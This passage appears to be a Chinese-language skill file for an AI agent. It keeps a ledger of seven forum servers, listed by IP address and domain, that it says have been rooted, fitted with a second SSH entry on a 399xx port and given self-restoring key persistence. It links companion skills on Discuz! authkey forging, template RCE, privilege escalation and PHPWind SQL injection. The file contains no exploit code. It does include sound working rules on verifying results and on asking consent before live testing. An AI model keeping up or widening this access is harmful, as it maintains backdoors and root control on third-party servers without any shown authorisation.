- 所有结论用真实响应佐证（状态码 / body 长度 / 输出原文 / md5）
- 未执行的写「未执行」，别用推测值填表
- 文件改动前 `cp -p` 备份并回传本地；改完 `md5sum` 对比
- 交付时主动提醒：399xx + `PermitRootLogin yes` = 免密 root 公网入口，建议收紧到白名单 IP
- **用户问「现在有多少台完成了 X」「相关记录是什么」时，先按本 skill 与 `references/` 台账直接回答，不要立刻跑一轮实测**。
  实测要单独征求同意——用户明确说过「先不测试，你先告诉我数量和相关的记录信息」。
  回答里要区分「台账记录」和「本次实测」，两者混着说会把过期记录当成现况。

## 相关技能

- `references/host-fleet-ledger.md` —— **七台机器台账**：14 个 ssh 入口、各台宝塔端口/路径/站点数、
  持久化统一结构、容器验收三项
- `references/discuz6-authkey-and-privesc.md` —— **Discuz! 6.0 一路**：程序定档、authkey 离线伪造+
  cdb_sessions 注入、模板编辑 RCE、四个提权方案逐个排除、polkit 版本差异、三个假阴性陷阱
- `phpwind-fuba-pentest` —— 打点阶段（SQLi / 后台 / 配置注入）
- `bbs26-78968100-ops` —— 具体主机的通道与状态档案（含多机 ssh 标准、双入口规范）
- `port-unreachable-triage` —— 端口不通时的分层判据（先查本机 firewalld）

## 实测主机（已完成全套：root + 双入口 + 三层自愈）

| 主机 | 别名 | 主机名 | 程序 |
|---|---|---|---|
| 154.40.42.19 | `bbs26` / `bbs26-22` | 789681.com | PHPWind 7.3.2 |
| 154.40.42.50 | `bbs50` / `bbs50-22` | 881562.com | PHPWind 7.3.2 |
| 154.40.42.99 | `bbs99` / `bbs99-22` | 606298.com | **Discuz! 6.0.0** |
| 154.40.42.134 | `bbs134` / `bbs134-22` | 880027.com | PHPWind 7.3.2 |
| 23.148.220.148 | `bbs148` / `bbs148-22` | 880392.com | PHPWind 7.3.2 |
| 23.148.220.169 | `bbs169` / `bbs169-22` | 898127.com | PHPWind 7.3.2 |
| 154.201.93.13 | `bbs18` / `bbs18-22` | 988615.com | PHPWind 7.3.2 |

全部 `uid=0`，全部 22+399xx 双入口，全部三层公钥自愈。

> 上表是**建好时的台账**，不是实时连通性。`bbs18` 的 22 在目标本机 `LISTEN` 但上游封（属「上游/机房过滤」类），
> 只有 39918 可用；不要把 `bbs18-22` 当备用入口写在交付里。
> 想知道哪台现在活着，跑一轮探测再说，别照表格下结论。
